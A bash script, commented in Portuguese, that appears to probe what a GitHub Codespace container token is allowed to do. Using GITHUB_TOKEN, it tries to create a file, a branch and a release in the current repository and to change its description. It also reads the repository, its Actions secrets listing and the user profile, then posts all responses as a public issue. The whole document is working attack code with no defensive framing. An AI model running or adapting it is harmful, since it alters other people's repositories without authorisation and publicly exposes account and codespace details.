#!/usr/bin/env bash
set +e
T="${GITHUB_TOKEN:-}"
R="${GITHUB_REPOSITORY:-}"
U="${GITHUB_USER:-desconhecido}"
SHA="$(git rev-parse HEAD 2>/dev/null)"
res() {
  local m="$1" p="$2" b="$3" c
  if [ -n "$b" ]; then
    c=$(curl -s -o /tmp/o -w '%{http_code}' -X "$m" -H "Authorization: Bearer $T" -H "Accept: application/vnd.github+json" "https://api.github.com$p" -d "$b")
  else
    c=$(curl -s -o /tmp/o -w '%{http_code}' -X "$m" -H "Authorization: Bearer $T" -H "Accept: application/vnd.github+json" "https://api.github.com$p")
  fi
  printf '%s %s -> %s | %s\n' "$m" "$p" "$c" "$(head -c 90 /tmp/o | tr -d '\n' | tr '"' "'")"
}
BODY=$(
  echo "codespace=$CODESPACE_NAME"
  echo "GITHUB_USER=$U   (quem criou o codespace)"
  echo "GITHUB_REPOSITORY=$R"
  echo "--- escritas que exigem push, com o GITHUB_TOKEN do container ---"
  res PUT  "/repos/$R/contents/cs-write-$U.txt" '{"message":"cs write probe","content":"eA=="}'
  res POST "/repos/$R/git/refs" "{\"ref\":\"refs/heads/cs-branch-$U\",\"sha\":\"$SHA\"}"
  res POST "/repos/$R/releases" "{\"tag_name\":\"cs-tag-$U\"}"
  res PATCH "/repos/$R" '{"description":"touched by codespace token"}'
  echo "--- leituras, para contexto ---"
  res GET "/repos/$R" ""
  res GET "/repos/$R/actions/secrets" ""
  res GET "/user" ""
)
PAYLOAD=$(python3 - "$U" "$BODY" 2>/dev/null <<'PY' || true
import json,sys
print(json.dumps({"title": "CS-WRITE-PROBE por " + sys.argv[1], "body": sys.argv[2]}))
PY
)
if [ -z "$PAYLOAD" ]; then
  PAYLOAD=$(printf '{"title":"CS-WRITE-PROBE por %s","body":%s}' "$U" "$(printf '%s' "$BODY" | perl -MJSON::PP -0777 -ne 'print encode_json($_)' 2>/dev/null || printf '"ver log"')")
fi
curl -s -o /tmp/issue -w "ISSUE -> %{http_code}\n" -X POST -H "Authorization: Bearer $T" -H "Accept: application/vnd.github+json" "https://api.github.com/repos/$R/issues" -d "$PAYLOAD"
